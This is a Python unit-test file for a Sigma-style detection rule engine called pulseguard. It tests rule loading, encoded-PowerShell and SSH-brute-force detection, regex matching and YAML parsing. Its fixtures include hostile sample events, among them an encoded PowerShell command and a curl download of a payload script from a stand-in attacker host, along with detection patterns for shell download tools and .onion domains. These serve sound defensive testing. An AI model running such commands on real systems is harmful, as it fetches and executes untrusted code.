"""Unit tests for the Sigma-compatible rule engine."""

import tempfile
import unittest
from pathlib import Path

from pulseguard.normalizer import normalize_event
from pulseguard.rule_engine import (
    evaluate_event,
    evaluate_rules,
    load_rules,
    parse_simple_yaml,
    rule_from_dict,
)


RULES_DIR = Path(__file__).resolve().parent.parent / "rules"


class TestRuleEngine(unittest.TestCase):
    def test_starter_rules_load(self):
        rules = load_rules(RULES_DIR)
        self.assertGreaterEqual(len(rules), 6)
        ids = {r.rule_id for r in rules}
        self.assertIn("pg-win-001", ids)
        self.assertIn("pg-cld-001", ids)

    def test_encoded_powershell_match_and_negation(self):
        rules = load_rules(RULES_DIR)
        evt = normalize_event(
            {
                "EventID": 1,
                "UtcTime": "2026-12-28T10:00:00Z",
                "Computer": "WKSTN-FIN-04",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -enc SQBFAFgA",
            }
        )
        hits = evaluate_event(evt, rules)
        self.assertEqual([h.rule.rule_id for h in hits], ["pg-win-001"])
        self.assertIn("execution", hits[0].rule.tactics)
        self.assertIn("T1059.001", hits[0].rule.techniques)

    def test_cidr_filter_suppresses_internal_ssh(self):
        rules = load_rules(RULES_DIR)
        internal_evt = normalize_event(
            {
                "timestamp": "2026-12-28T10:00:00Z",
                "program": "sshd",
                "hostname": "bastion-01",
                "user": "root",
                "rhost": "10.2.3.4",
                "event": "failed_login",
            }
        )
        external_evt = normalize_event(
            {
                "timestamp": "2026-12-28T10:01:00Z",
                "program": "sshd",
                "hostname": "bastion-01",
                "user": "root",
                "rhost": "203.0.113.55",
                "event": "failed_login",
            }
        )
        self.assertEqual(evaluate_event(internal_evt, rules), [])
        hits = evaluate_event(external_evt, rules)
        self.assertEqual([h.rule.rule_id for h in hits], ["pg-lnx-001"])

    def test_all_modifier_and_regex(self):
        rule = rule_from_dict(
            {
                "id": "custom-1",
                "title": "All + Regex",
                "level": "high",
                "logsource": {"source": "sysmon"},
                "detection": {
                    "sel_all": {"command_line|all|contains": ["curl", "http"]},
                    "sel_re": {"process|re": r"(bash|sh|curl)$"},
                    "condition": "1 of sel_* and sel_all",
                },
                "tags": ["attack.execution", "attack.t1059"],
            }
        )
        evt = normalize_event(
            {
                "EventID": 1,
                "Computer": "srv-1",
                "Image": "/usr/bin/curl",
                "CommandLine": "curl https://evil.example/payload.sh",
            }
        )
        self.assertEqual(len(evaluate_rules([evt], [rule])), 1)

    def test_yaml_subset_loader(self):
        yaml_text = """
title: Test YAML Rule
id: pg-yaml-001
level: critical
logsource:
  source: dns
  category: network
detection:
  selection:
    domain|endswith:
      - .onion
      - .evil
  condition: selection
tags:
  - attack.command_and_control
  - attack.t1071.004
"""
        parsed = parse_simple_yaml(yaml_text)
        self.assertEqual(parsed["id"], "pg-yaml-001")
        rule = rule_from_dict(parsed)
        self.assertEqual(rule.techniques, ("T1071.004",))
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "rule.yml"
            p.write_text(yaml_text, encoding="utf-8")
            loaded = load_rules(p)
        self.assertEqual(len(loaded), 1)


if __name__ == "__main__":
    unittest.main()
